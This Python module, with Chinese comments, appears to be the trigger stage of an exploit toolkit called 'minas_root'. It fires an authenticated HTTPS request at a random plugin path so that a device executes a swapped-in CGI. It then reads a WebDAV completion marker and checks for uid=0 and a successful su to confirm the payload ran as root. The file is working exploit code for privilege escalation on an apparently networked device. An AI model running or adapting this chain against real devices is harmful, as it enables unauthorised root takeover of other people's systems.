"""s05_02_trigger — 一个带令牌的 HTTPS 请求，让设备去执行刚换入的 cgi。

为什么用随机路径：`/plugin/<uid>/<插件>/x<随机>` 只要落在插件目录下就会走同一个分发器，
带随机尾巴避免撞上真实资源、也避免被任何缓存命中。
判定不只看正文：cgi 内部最多等 60 秒，HTTP 读取可能先结束，所以正文不完整时
再读一次 root 写进暂存目录的完成标记（上游也是这么兜的）。
"""
import secrets

from minas_root.transport import http_client as c02_02_http, dav
from minas_root.payload import root_payload as c03_01_root_payload, cgi as c03_02_cgi

PLUGIN_PORT = 443


def trigger(context, host, uid, plugin, token, server_name=None, timeout=45):
    """返回 (HTTP 状态码, cgi 正文文本)。"""
    path = "/plugin/%s/%s/x%s" % (uid, plugin, secrets.token_hex(4))
    code, body = c02_02_http.request(context, host, PLUGIN_PORT, "GET", path,
                                     {"Authorization": token}, None, timeout,
                                     server_name=server_name)
    return code, body.decode("utf-8", "replace")


def fetch_marker(context, host, auth, pool, server_name=None, timeout=10):
    """读 root 写下的完成标记；读不到返回空串。"""
    url = dav.dav_path(pool, "data", c03_02_cgi.WORK_DIR, "done")
    try:
        code, body = dav.request(context, host, auth, "GET", url, timeout=timeout,
                                 server_name=server_name)
    except OSError:
        return ""
    return body.decode("utf-8", "replace").strip() if code == 200 else ""


def analyze(text, marker=""):
    """判定 payload 是否以 root 跑完：完成标记形如 `ok uid=0`，su 退出码 0。"""
    fields = c03_02_cgi.parse_output(text)
    su_exit = fields.get("su_exit", "")
    done = fields.get("done") or marker
    problems = []
    if not fields.get("stage1_uid") and not c03_01_root_payload.marker_ok(done):
        problems.append("没有出现 stage1_uid：cgi 可能没被执行（权限位或分发器问题）")
    if su_exit and su_exit != "0":
        problems.append("su 退出码 %s：提权没有成功" % su_exit)
    if not c03_01_root_payload.marker_ok(done):
        problems.append("完成标记不对（读到 %r）" % (done[:60],))
    return {"ok": not problems, "fields": fields, "problems": problems}
